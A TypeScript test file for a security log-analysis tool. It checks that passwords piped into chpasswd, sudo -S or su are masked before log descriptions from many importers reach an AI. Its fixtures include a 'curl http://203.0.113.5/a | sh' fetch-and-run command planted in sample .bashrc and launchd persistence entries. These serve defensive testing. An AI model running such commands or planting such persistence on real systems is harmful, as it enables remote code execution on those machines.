import { describe, expect, it } from "vitest";
import { promptDescription } from "../../src/analysis/ai/promptDescription.js";
import { boundedDescription, boundedTextTo } from "../../src/analysis/aggKey.js";
import { parseAuditdLog } from "../../src/analysis/auditdImport.js";
import { parseShellHistoryFile } from "../../src/analysis/bashHistoryImport.js";
import { parseJournald } from "../../src/analysis/journaldImport.js";
import { parseLinuxPersist } from "../../src/analysis/linuxPersistImport.js";
import { parseMacPersist } from "../../src/analysis/macosPersistImport.js";
import { parseOsqueryLog } from "../../src/analysis/osqueryImport.js";
import { parseSiemExport } from "../../src/analysis/siemImport.js";
import { parseSysdig } from "../../src/analysis/sysdigImport.js";
import { parseSyslog } from "../../src/analysis/syslogImport.js";
import { parseVelociraptorJson } from "../../src/analysis/velociraptorImport.js";
import { leak, masked, words } from "./cutMaskingFixtures.js";

// #4271: here the word that marks a password can stand BEHIND it, so a row ends before a password that the
// length limit would keep without that word. Every value is made up.
const PW = ["Zk9!", "fed", "Qx7+", "Lm4vTr2"].join("");
const AUDIT = "msg=audit(1717200000.000:7):";
const velo = (row: object): string => JSON.stringify([{ ...row, Fqdn: "h1.example" }]);

const ACCOUNT = ["s", "vc"].join("");
/** Something a persistence import reports, so that the command behind it gets a row. */
const FETCH = "curl http://203.0.113.5/a | sh; ";
const xml = (t: string): string => t.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;");
const launchd = (command: string, path = "/Library/LaunchDaemons/x.plist"): string =>
  `==> ${path} <==\n<?xml version="1.0"?><plist version="1.0"><dict><key>Label</key>` +
  `<string>com.vendor.x</string><key>ProgramArguments</key><array><string>/bin/sh</string><string>-c</string>` +
  `<string>${xml(FETCH + command)}</string></array><key>RunAtLoad</key><true/></dict></plist>`;
const sysdig = (row: object): string => parseSysdig(JSON.stringify(row)).events[0].description;

/** [importer, the description of its row for one command, the characters of the command it stores]. */
const IMPORTERS: readonly (readonly [string, (command: string) => string, number])[] = [
  ["shell history", (c) => parseShellHistoryFile(`#1717200000\n${c}`).events[0].description, 568],
  [
    "osquery",
    (c) =>
      parseOsqueryLog(
        JSON.stringify({
          name: "processes",
          hostIdentifier: "web01",
          unixTime: 1717200000,
          action: "added",
          columns: { cmdline: c, uid: "1000" },
        }),
      ).events[0].description,
    120,
  ],
  [
    "auditd",
    (c) =>
      parseAuditdLog(
        [
          `type=SYSCALL ${AUDIT} arch=c000003e syscall=59 success=yes exit=0 pid=71 auid=1000 uid=0 comm="bash" exe="/usr/bin/bash" key="exec"`,
          `type=PROCTITLE ${AUDIT} proctitle=${Buffer.from(c).toString("hex").toUpperCase()}`,
        ].join("\n"),
      ).events[0].description,
    200,
  ],
  [
    "journald",
    (c) =>
      parseJournald(
        JSON.stringify({
          __REALTIME_TIMESTAMP: "1717200000000000",
          PRIORITY: "4",
          MESSAGE: c,
          SYSLOG_IDENTIFIER: "backup",
          _HOSTNAME: "web01",
        }),
      ).events[0].description,
    582,
  ],
  [
    "sysdig",
    (c) => sysdig({ "evt.type": "execve", "evt.dir": "<", "proc.name": "bash", "evt.info": c }),
    576,
  ],
  [
    "Falco",
    (c) => sysdig({ rule: "Shell in container", priority: "Warning", output: c, hostname: "web01" }),
    567,
  ],
  [
    "Linux persistence",
    (c) =>
      parseLinuxPersist("l.txt", `==> /home/${ACCOUNT}/.bashrc <==\n${FETCH}${c}`, {}, "2026-06-01T00:00:00Z")
        .events[0].description,
    268,
  ],
  [
    "macOS persistence",
    (c) => parseMacPersist("m.txt", launchd(c), {}, "2026-06-01T00:00:00Z").events[0].description,
    240,
  ],
  ["syslog", (c) => parseSyslog(`<12>Jun  1 00:00:00 web01 backup: ${c}`).events[0].description, 585],
  [
    "Velociraptor shell history",
    (c) =>
      parseVelociraptorJson(
        velo({
          Line: c,
          OSPath: "/home/lab.example/.bash_history",
          _Source: "Linux.Sys.BashHistory",
        }),
      ).events[0].description,
    530,
  ],
  [
    "Velociraptor message",
    (c) => parseVelociraptorJson(velo({ Message: c, _Source: "Generic.Client.Info" })).events[0].description,
    575,
  ],
  [
    "SIEM message",
    (c) =>
      parseSiemExport(JSON.stringify([{ "@timestamp": "2024-06-01T00:00:00Z", message: c, host: "web01" }]))
        .events[0].description,
    570,
  ],
];

const FORMS: readonly (readonly [string, string])[] = [
  ["chpasswd pipe", `echo 'admin:${PW}' | chpasswd`],
  ["sudo -S pipe", `echo '${PW}' | sudo -S id`],
  ["sudo -S here-string", `sudo -S id <<< '${PW}'`],
  ["chpasswd here-string", `chpasswd <<< 'admin:${PW}'`],
  ["su pipe", `echo '${PW}' | su - root -c id`],
  ["su here-string", `su root <<< '${PW}'`],
  ["chpasswd here-document", `chpasswd <<EOF admin:${PW} EOF`],
];

describe.each(IMPORTERS)("a password on standard input, cut by the %s import (#4271)", (_n, row, limit) => {
  it.each(FORMS)("%s: the AI gets no part of the password", (_name, text) => {
    for (let before = Math.max(5, limit - text.length - 30); before <= limit + 30; before++) {
      const description = row(`curl ${words(before - 5)}; ${text}; ${words(90)}`);
      for (const sent of [description, promptDescription(description)])
        expect(leak(masked(sent), PW), `${before} characters before`).toBe("");
    }
  });

  it("a long command with no password keeps its stored length", () => {
    const tail = "; echo done | sudo tee /etc/motd; cat x | sudo sh; ";
    const lengths = new Set<number>();
    for (let before = limit - 60; before <= limit; before += 3) {
      const description = row(`curl ${words(before - 5)}${tail}${words(700)}`);
      // A row that ends in the "su" of a cut "sudo" reads as a pipe into su: the AI loses that one word.
      const sent = /\| su(?:#[0-9a-f]{16})?(?: -? ?@ \S+)?$/.test(description)
        ? masked(description).replace("echo [REDACTED_SECRET] | su", "echo done | su")
        : masked(description);
      expect(sent).not.toContain("REDACTED");
      lengths.add(description.length);
    }
    expect(lengths.size).toBe(1);
  });
});

it("a description with no password is cut as before", () => {
  const text = `echo done | sudo tee /etc/motd ${words(700)}`;
  expect(boundedDescription(text, 600)).toBe(boundedTextTo(text, 600));
});

// The text shortened for the AI is cut a second time, at its own length and from both ends.
it.each(FORMS)("%s across the cut of a shortened description: no part of the password", (_name, text) => {
  for (let at = 0; at <= 1400; at += 3) {
    for (const line of [
      `curl ${words(at)}; ${text}; ${words(1500)}`,
      `curl ${words(1500)}; ${text}; ${words(at)}`,
    ]) {
      expect(leak(masked(promptDescription(line)), PW), `${at}`).toBe("");
    }
  }
});

// A persistence description is cut twice: the collected line at 300 characters, the whole row at 900. A long
// artifact path moves the second cut into the line.
const longPath = (length: number, file: string): string => `${"/dir".repeat(Math.ceil(length / 4))}/${file}`;
const persisted = {
  Linux: (c: string, path: string) =>
    parseLinuxPersist("l.txt", `==> ${path} <==\n${FETCH}${c}`, {}, "2026-06-01T00:00:00Z").events[0]
      .description,
  macOS: (c: string, path: string) =>
    parseMacPersist("m.txt", launchd(c, path), {}, "2026-06-01T00:00:00Z").events[0].description,
};
const PATHS = {
  Linux: (length: number) => `/home/${ACCOUNT}${longPath(length, ".bashrc")}`,
  macOS: (length: number) => `/Library/LaunchDaemons${longPath(length, "x.plist")}`,
};

describe.each(["Linux", "macOS"] as const)("the 900-character cut of a %s persistence row (#4286)", (os) => {
  // The path is as long as it takes to leave about 160 characters of the row for the collected line.
  const short = persisted[os]("x", PATHS[os](4));
  const path = PATHS[os](900 - 160 - short.indexOf(FETCH));

  it.each(FORMS)("%s: the AI gets no part of the password", (_name, text) => {
    const room = 160 - FETCH.length - text.length;
    for (let before = Math.max(5, room - 30); before <= room + text.length + 30; before++) {
      const description = persisted[os](`${words(before - 2)}; ${text}; ${words(90)}`, path);
      expect(description.length).toBeLessThanOrEqual(900);
      expect(leak(masked(description), PW), `${before} characters before`).toBe("");
    }
  });
});

it("a here-document written on real lines in a launchd job is masked", () => {
  const description = persisted.macOS(`chpasswd <<EOF\nadmin:${PW}\nEOF`, PATHS.macOS(4));
  expect(description).toContain("chpasswd <<EOF admin:");
  expect(leak(masked(description), PW)).toBe("");
});
